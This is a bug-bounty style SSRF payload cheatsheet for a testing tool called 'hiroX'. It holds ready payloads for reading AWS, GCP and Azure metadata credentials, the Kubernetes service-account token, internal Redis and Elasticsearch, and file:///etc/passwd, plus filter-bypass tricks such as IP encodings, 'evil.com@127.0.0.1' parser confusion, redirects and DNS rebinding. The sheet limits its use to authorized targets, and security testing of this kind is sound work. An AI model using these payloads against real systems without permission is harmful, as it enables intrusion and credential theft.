<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# SSRF payload cheatsheet

## When to use

Use this when the server fetches a URL you control or influence: link previews, avatar and image import, webhook registration, screenshot or PDF rendering, file import, and proxy endpoints. The signal is a parameter that accepts an absolute URL or host plus a feature that makes the server reach out. Plant an out-of-band canary before probing internal addresses; blind claims require a callback.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| URL parameter | `https://x.<collab>/hx-73918` | DNS and HTTP hit from the server IP |
| JSON body field | `{"url":"https://x.<collab>/hx-73918"}` | callback, plus body if full-read |
| Link preview or unfurl | external URL with a unique path | callback identifies the sink |
| Screenshot, PDF, headless | page embedding `http://169.254.169.254/...` | metadata content in output or OOB |
| Webhook or import | URL that returns 307 or 308 to an internal target | second hop callback or internal body |
| file:// capable fetcher | `file:///etc/passwd` | file contents returned |

## Canary

Generate a fresh OOB payload per candidate parameter and send one request per payload; batching destroys attribution. Put a unique path token in the URL, for example `https://x.<collab>/hx-73918`, and confirm the listener reports the queried subdomain. If the listener keys only by payload ID, isolate requests rather than relying on labels.

## Minimal payloads

| Goal | Payload |
|---|---|
| Egress check | `http://x.<collab>/hx-73918` |
| Localhost | `http://127.0.0.1:80/`, `http://localhost:8080/` |
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` |
| Azure | `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` |
| Kubernetes token | `file:///var/run/secrets/kubernetes.io/serviceaccount/token` |
| Internal service | `http://127.0.0.1:6379/`, `http://127.0.0.1:9200/` |
| File read | `file:///etc/passwd` |

GCP and Azure expect metadata headers; test whether the fetcher adds them or whether you can inject them through a CRLF or header parameter.

## Encoding and bypasses

- IPv4 forms: `2130706433`, `0x7f000001`, `0177.0.0.1`, `127.1`, `0`.
- IPv6 forms: `[::1]`, `[::ffff:127.0.0.1]`, `[::ffff:169.254.169.254]`.
- Hostnames: `localtest.me`, `127.0.0.1.nip.io`, `<anything>.localhost`.
- Parser confusion: `http://evil.com@127.0.0.1/`, `http://127.1.1.1:80\@127.2.2.2:80/`, `http:127.0.0.1/`.
- Redirect: an allowlisted host answers 307 or 308 toward the internal target; the fetcher follows.
- DNS rebinding: alternate A records between a public IP and `169.254.169.254` across validation and fetch.
- Decode layers: base64 or double-URL-encode the internal URL when the filter inspects raw input and the backend decodes first.
- Path confusion: `;/` or matrix segments so the edge routes a benign path while the origin fetches the URL.
- Scheme tricks: case variation, `dict:`, `gopher:`, and on Java `jar:` or `netdoc:` when only http and https are expected.

## Confirmation

A DNS and HTTP callback with the server source IP and a non-browser User-Agent proves egress. Then prove reach: a distinct status or body from a link-local address, such as a 401 from the metadata service, against a public control URL proves access to a non-routable network. Full-read SSRF means the upstream body returns to you; blind SSRF alone needs an internal service reached or data exfiltrated. Stop at the first proof and do not use any credential you retrieve.

## False positives and traps

- The server echoes your URL in an error; the string was formatted, not fetched.
- A different status for `localhost` comes from the URL validator, not from a request.
- A delay is DNS resolution inside the parser, not a completed fetch.
- One payload fired across several fields produces callbacks you cannot attribute; isolate per parameter.
- A callback from your own browser or an unfurl crawler is not the target server.
- Egress to your collaborator proves outbound access, not internal reach; do not claim metadata access without a response or distinct internal behavior.

## Write-back

```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

Use `--class ssrf` for this sheet. New endpoint: `hx op add --method POST --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class ssrf --asset ...` then `hx report new --finding <F-ID>`.

Authorized, in-scope targets only. Keep the proof minimal, do not bulk-extract data, and redact cookies, tokens, and third-party PII from evidence.
